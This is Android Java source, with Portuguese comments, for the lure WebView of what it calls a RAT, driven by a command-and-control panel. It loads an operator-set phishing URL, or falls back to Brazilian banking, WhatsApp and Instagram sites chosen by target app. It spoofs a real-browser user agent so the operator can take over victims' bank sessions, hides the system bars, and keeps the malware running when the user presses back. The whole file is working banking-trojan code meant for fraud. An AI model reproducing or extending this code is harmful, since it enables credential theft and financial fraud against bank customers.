package com.seguranca.protecao;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.graphics.Color;
import android.os.Build;
import android.os.Bundle;
import android.util.Log;
import android.view.View;
import android.view.ViewGroup;
import android.view.WindowManager;
import android.webkit.CookieManager;
import android.webkit.WebChromeClient;
import android.webkit.WebResourceRequest;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.FrameLayout;
import android.widget.ProgressBar;

/**
 * Lure WebView.
 *
 * Abre a URL definida no build (CommandControlService.WEBVIEW_URL), a URL passada
 * por Intent, ou a URL configurada em runtime pelo painel (prefs "lure_url").
 * A lista de bancos BR é só o último fallback — o build normal usa URL própria.
 *
 * O objetivo é parecer um app real: barra de progresso, cookies persistentes,
 * navegação interna e nenhuma tela de "carregando" travada.
 */
public class WebViewActivity extends Activity {
    private static final String TAG = "WebViewActivity";
    private static final String EXTRA_URL = "url";
    private static final String EXTRA_TARGET_PACKAGE = "target_package";
    private static final String PREFS_LURE = "rat_prefs";
    private static final String PREF_LURE_URL = "lure_url";

    private WebView webView;
    private ProgressBar progressBar;

    /** Define a URL do lure em runtime (chamado pelo painel via SET_LURE_URL). */
    public static void setLureUrl(Context context, String url) {
        if (context == null) return;
        context.getSharedPreferences(PREFS_LURE, Context.MODE_PRIVATE)
                .edit()
                .putString(PREF_LURE_URL, url == null ? "" : url.trim())
                .apply();
    }

    public static String getLureUrl(Context context) {
        if (context == null) return "";
        return context.getSharedPreferences(PREFS_LURE, Context.MODE_PRIVATE)
                .getString(PREF_LURE_URL, "");
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        applyImmersiveMode();

        FrameLayout root = new FrameLayout(this);
        root.setLayoutParams(new ViewGroup.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.MATCH_PARENT
        ));
        root.setBackgroundColor(Color.WHITE);

        webView = new WebView(this);
        webView.setLayoutParams(new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.MATCH_PARENT
        ));
        webView.setBackgroundColor(Color.WHITE);

        progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        FrameLayout.LayoutParams progressParams = new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                dpToPx(3)
        );
        progressBar.setLayoutParams(progressParams);
        progressBar.setMax(100);

        configureSettings();

        String targetPkg = getIntent() != null ? getIntent().getStringExtra(EXTRA_TARGET_PACKAGE) : null;
        String url = resolveUrl(targetPkg);

        if (url == null) {
            Log.e(TAG, "Nenhuma URL resolvida para o WebView");
            finish();
            return;
        }

        Log.d(TAG, "Carregando lure: " + url + (targetPkg != null ? " (app=" + targetPkg + ")" : ""));

        webView.setWebViewClient(new WebViewClient() {
            @Override
            public boolean shouldOverrideUrlLoading(WebView view, WebResourceRequest request) {
                String next = request.getUrl().toString();
                if (next.startsWith("http://") || next.startsWith("https://")) {
                    view.loadUrl(next);
                    return true;
                }
                // intents://, whatsapp://, mailto: etc. seguem para o app de destino
                try {
                    startActivity(new Intent(Intent.ACTION_VIEW, request.getUrl()));
                } catch (Exception ignored) {}
                return true;
            }

            @Override
            public boolean shouldOverrideUrlLoading(WebView view, String next) {
                view.loadUrl(next);
                return true;
            }
        });

        webView.setWebChromeClient(new WebChromeClient() {
            @Override
            public void onProgressChanged(WebView view, int newProgress) {
                if (progressBar == null) return;
                progressBar.setProgress(newProgress);
                progressBar.setVisibility(newProgress >= 100 ? View.GONE : View.VISIBLE);
            }
        });

        root.addView(webView);
        root.addView(progressBar);
        setContentView(root);

        webView.loadUrl(url);
    }

    private void applyImmersiveMode() {
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            getWindow().setDecorFitsSystemWindows(false);
            getWindow().getInsetsController().hide(
                    android.view.WindowInsets.Type.statusBars() |
                    android.view.WindowInsets.Type.navigationBars()
            );
            getWindow().getInsetsController().setSystemBarsBehavior(
                    android.view.WindowInsetsController.BEHAVIOR_SHOW_TRANSIENT_BARS_BY_SWIPE
            );
        } else {
            getWindow().getDecorView().setSystemUiVisibility(
                    View.SYSTEM_UI_FLAG_FULLSCREEN |
                    View.SYSTEM_UI_FLAG_HIDE_NAVIGATION |
                    View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY |
                    View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN |
                    View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION |
                    View.SYSTEM_UI_FLAG_LAYOUT_STABLE
            );
        }
    }

    private void configureSettings() {
        WebSettings settings = webView.getSettings();
        settings.setJavaScriptEnabled(true);
        settings.setDomStorageEnabled(true);
        settings.setDatabaseEnabled(true);
        settings.setUseWideViewPort(true);
        settings.setLoadWithOverviewMode(true);
        settings.setBuiltInZoomControls(true);
        settings.setDisplayZoomControls(false);
        settings.setJavaScriptCanOpenWindowsAutomatically(true);
        settings.setAllowFileAccess(true);
        settings.setAllowContentAccess(true);
        settings.setMediaPlaybackRequiresUserGesture(false);
        settings.setMixedContentMode(WebSettings.MIXED_CONTENT_COMPATIBILITY_MODE);

        // Login real: cookies persistentes e User-Agent de Chrome mobile.
        // Sem isso o banco devolve "navegador não suportado" e o operador perde a sessão.
        try {
            CookieManager.getInstance().setAcceptCookie(true);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                CookieManager.getInstance().setAcceptThirdPartyCookies(webView, true);
            }
        } catch (Exception ignored) {}

        try {
            String ua = settings.getUserAgentString();
            if (ua != null && ua.contains("; wv")) {
                settings.setUserAgentString(ua.replace("; wv", ""));
            }
        } catch (Exception ignored) {}

        // Isola storage por app clonado (Pasta Segura) para não vazar sessão entre lures
        String targetPkg = getIntent() != null ? getIntent().getStringExtra(EXTRA_TARGET_PACKAGE) : null;
        if (targetPkg != null && !targetPkg.trim().isEmpty()) {
            String isoDir = getDir("secure_folder_" + targetPkg.replaceAll("[^a-zA-Z0-9_]", "_"), MODE_PRIVATE).getAbsolutePath();
            try {
                settings.setDatabasePath(isoDir);
                settings.setGeolocationDatabasePath(isoDir);
            } catch (Exception e) {
                Log.w(TAG, "Falha ao isolar storage: " + e.getMessage());
            }
        }
    }

    /** URL da Intent > URL do build > URL do painel > fallback por pacote alvo. */
    private String resolveUrl(String targetPkg) {
        String url = getIntent() != null ? getIntent().getStringExtra(EXTRA_URL) : null;
        if (url == null || url.trim().isEmpty()) {
            url = CommandControlService.WEBVIEW_URL;
        }
        if (url == null || url.trim().isEmpty()) {
            url = getLureUrl(this);
        }
        if (url == null || url.trim().isEmpty()) {
            url = fallbackForPackage(targetPkg);
        }
        if (url == null || url.trim().isEmpty()) {
            return null;
        }
        if (!url.startsWith("http://") && !url.startsWith("https://")) {
            url = "https://" + url;
        }
        return url;
    }

    private String fallbackForPackage(String targetPkg) {
        if (targetPkg == null) {
            return "https://www.google.com";
        }
        String pkg = targetPkg.toLowerCase();
        if (pkg.contains("caixa")) return "https://internetbanking.caixa.gov.br";
        if (pkg.contains("itau")) return "https://www.itau.com.br";
        if (pkg.contains("santander")) return "https://www.santander.com.br";
        if (pkg.contains("bradesco")) return "https://banco.bradesco";
        if (pkg.contains("nubank") || pkg.contains("nu.production")) return "https://nubank.com.br";
        if (pkg.contains("whatsapp")) return "https://web.whatsapp.com";
        if (pkg.contains("instagram")) return "https://www.instagram.com";
        return "https://www.google.com";
    }

    private int dpToPx(int dp) {
        return (int) (dp * getResources().getDisplayMetrics().density);
    }

    @Override
    public void onBackPressed() {
        if (webView != null && webView.canGoBack()) {
            webView.goBack();
        } else {
            // Minimiza em vez de fechar: o serviço continua vivo
            moveTaskToBack(true);
        }
    }

    @Override
    protected void onDestroy() {
        if (webView != null) {
            try {
                webView.stopLoading();
                webView.destroy();
            } catch (Exception ignored) {}
            webView = null;
        }
        super.onDestroy();
    }
}
